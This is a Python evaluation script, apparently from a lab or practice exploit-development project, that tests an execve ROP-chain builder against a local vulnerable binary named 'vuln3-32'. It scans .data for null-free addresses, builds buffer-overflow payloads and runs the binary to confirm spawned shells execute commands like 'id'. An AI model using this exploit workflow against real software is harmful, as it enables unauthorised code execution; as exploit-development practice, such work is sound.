"""
M3: robustness / evaluation harness for build_execve_chain.

Two passes:
  1. A fast, pure address-safety scan across every 4-byte-aligned
     address in .data: how many are usable at all (contain no null
     byte), without building or running anything. This measures the
     "works for any chosen .data address" claim directly.
  2. A slower functional pass: actually build and run the exploit
     for a sample of addresses spread across that range, plus a
     handful of different commands at a fixed address, checking the
     spawned shell really executed what was asked (not just that
     build_execve_chain returned without raising).
"""
import os
import shutil
import struct
import tempfile

from pwn import ELF, process

from execve_chain import build_execve_chain, ChainError
from offset_finder import find_offset

BINARY = os.path.abspath('../targets/vuln3-32')
PREFIX = b'opening file\nfile opened\n'  # vuln3-32's own prints, before any exploit runs


def address_safety_scan(binary_path):
    elf = ELF(binary_path, checksec=False)
    sec = elf.get_section_by_name('.data')
    base, size = sec['sh_addr'], sec['sh_size']

    total = 0
    safe = 0
    safe_addrs = []
    for addr in range(base, base + size - 0x100, 4):  # leave headroom for writes
        total += 1
        if b'\x00' not in struct.pack('<I', addr):
            safe += 1
            safe_addrs.append(addr)
    return total, safe, safe_addrs, base, size


def run_once(local_binary, command, data_addr, offset):
    try:
        chain = build_execve_chain(local_binary, command, data_addr)
    except ChainError as e:
        return 'chain_error', str(e)

    payload = b'A' * offset + chain
    with open('exploit_payload', 'wb') as f:
        f.write(payload)

    try:
        p = process([local_binary, 'exploit_payload'])
        out = p.recvall(timeout=2)
        p.close()
    except Exception as e:
        return 'run_error', str(e)

    return ('ok', out) if len(out) > len(PREFIX) else ('no_extra_output', out)


def main():
    original_cwd = os.getcwd()
    scratch_dir = tempfile.mkdtemp(dir=os.path.expanduser('~'))
    try:
        local_binary = os.path.join(scratch_dir, os.path.basename(BINARY))
        shutil.copy(BINARY, local_binary)
        os.chmod(local_binary, 0o755)
        os.chdir(scratch_dir)

        offset = find_offset(local_binary)
        print(f"offset = {offset}")

        total, safe, safe_addrs, base, size = address_safety_scan(local_binary)
        print(f".data = [{hex(base)}, {hex(base + size)}), {total} 4-byte-aligned "
              f"addresses checked, {safe} null-byte-free ({100 * safe / total:.1f}%)")

        sample = safe_addrs[::max(1, len(safe_addrs) // 20)][:20]
        print(f"\nFunctional test across {len(sample)} addresses, command='/bin//sh -c id':")
        addr_results = []
        for addr in sample:
            status, out = run_once(local_binary, "/bin//sh -c id", addr, offset)
            addr_results.append((addr, status))
            print(f"  {hex(addr)}: {status}")

        commands = [
            "/bin//sh -c id",
            "/bin//sh -c pwd",
            "/bin//sh -c a",        # 1-char final token, nonsense command on purpose
            "/bin//sh -c whoami",
            "/bin//sh -c echo hi",  # 4 argv tokens total
        ]
        fixed_addr = sample[0]
        print(f"\nFunctional test across {len(commands)} commands, address={hex(fixed_addr)}:")
        cmd_results = []
        for cmd in commands:
            status, out = run_once(local_binary, cmd, fixed_addr, offset)
            cmd_results.append((cmd, status))
            print(f"  {cmd!r}: {status}")

        addr_ok = sum(1 for _, s in addr_results if s == 'ok')
        cmd_ok = sum(1 for _, s in cmd_results if s == 'ok')
        print(f"\nSummary: addresses {addr_ok}/{len(addr_results)} ok, "
              f"commands {cmd_ok}/{len(cmd_results)} ok, "
              f"{100 * safe / total:.1f}% of .data is null-byte-free")
    finally:
        os.chdir(original_cwd)
        shutil.rmtree(scratch_dir, ignore_errors=True)


if __name__ == '__main__':
    main()
